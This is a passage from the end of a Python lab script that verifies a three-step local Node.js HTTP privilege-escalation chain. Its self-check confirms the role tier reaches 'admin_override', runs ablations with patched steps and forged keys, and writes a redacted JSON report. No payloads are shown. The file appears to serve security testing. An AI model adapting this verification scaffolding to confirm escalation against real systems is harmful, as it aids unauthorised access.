        post_s3_http_state={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0, "approved_by_ticket_sha256": None},
        pre_disk_sha256="sha_pre",
        post_s1_disk_sha256="sha_pre",
        post_s2_disk_sha256="sha_pre",
        post_s3_disk_sha256="sha_pre",
        post_s3_disk_policy={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0, "approved_by_ticket_sha256": None},
        s1_key_matched_server=False,
        s2_ticket_exists_after_s2=False,
        expected_target_tier="admin_override",
        expected_ticket_sha256="abc",
    )
    c_missing_node = run_node_chain_verification(force_backend="none")

    live_rep = run_node_chain_verification()
    live_executed = live_rep["verdict"] != "not_tried"

    contract_checks = {
        "schema_version_ok": live_rep.get("schema_version") == SCHEMA_VERSION,
        "oracle_confirms_true_3step_transition": c_pos["chain_verified"] is True,
        "oracle_refutes_unchanged_state": c_neg["chain_verified"] is False and c_neg["admin_state_unchanged"] is True,
        "missing_node_honest_not_tried": (
            c_missing_node["verdict"] == "not_tried"
            and c_missing_node.get("environment_status") == "missing_node_runtime"
        ),
        "pii_redacted": ("C:" + "\\Users\\") not in json.dumps(redact_value(live_rep)),
    }

    live_checks: dict[str, bool] = {}
    if live_executed:
        ca = live_rep.get("chain_assertions") or {}
        live_checks = {
            "live_verdict_confirmed": live_rep["verdict"] == "confirmed",
            "live_vuln_full_chain_verified": ca.get("vuln_full_chain_verified") is True,
            "live_ablate_s1_patched_blocks_chain": ca.get("ablate_s1_patched_blocks_chain") is True,
            "live_ablate_s2_patched_blocks_chain": ca.get("ablate_s2_patched_blocks_chain") is True,
            "live_ablate_s3_direct_rejected": ca.get("ablate_s3_direct_rejected") is True,
            "live_ablate_forged_key_rejected_by_hmac": ca.get("ablate_forged_key_rejected_by_hmac") is True,
            "live_variant_dynamic_key_verified": ca.get("variant_dynamic_key_and_path_verified") is True,
            "live_clean_room_replay_verified": ca.get("clean_room_replay_verified") is True,
            "live_zero_raw_key_leaked": live_rep.get("no_raw_key_leaked") is True,
        }

    contract_ok = all(contract_checks.values())
    live_ok = live_executed and bool(live_checks) and all(live_checks.values())
    passed = (contract_ok and live_ok) if require_live_backend else (contract_ok and (live_ok if live_executed else True))
    return {
        "self_check": "PASS" if passed else "FAIL",
        "scope": "live_node_3step_zk_chain_and_contract" if live_executed else "contract_only_no_node_runtime",
        "node_version": live_rep.get("node_version"),
        "live_executed": live_executed,
        "live_verdict": live_rep["verdict"],
        "contract_checks": contract_checks,
        "live_checks": live_checks,
        "pass": passed,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Real 3-step zero-knowledge local Node.js HTTP chain proof lab.")
    parser.add_argument("--self-check", action="store_true", help="Run self-check and print PASS=True/False.")
    parser.add_argument("--require-live-backend", action="store_true", help="Fail if local Node.js runtime unavailable.")
    parser.add_argument("--out", type=str, default="", help="Write JSON report outside Git (default: temp dir).")
    args = parser.parse_args(argv)

    if args.self_check:
        res = self_check(require_live_backend=args.require_live_backend)
        print(json.dumps(res, indent=2))
        print(f"PASS={res['pass']}")
        return 0 if res["pass"] else 1

    rep = run_node_chain_verification()
    out_path = Path(args.out) if args.out else Path(tempfile.gettempdir()) / "toolgraph_node_3step_chain_report.json"
    out_path.write_text(json.dumps(rep, indent=2), encoding="utf-8")
    print(
        json.dumps(
            {
                "verdict": rep["verdict"],
                "node_version": rep.get("node_version"),
                "zero_knowledge_attacker_boundary": rep.get("zero_knowledge_attacker_boundary"),
                "chain_assertions": rep.get("chain_assertions"),
                "no_raw_key_leaked": rep.get("no_raw_key_leaked"),
                "report_path": strip_host_path(str(out_path)),
            },
            indent=2,
        )
    )
    return 0 if rep["verdict"] == "confirmed" else 2


if __name__ == "__main__":
    raise SystemExit(main())
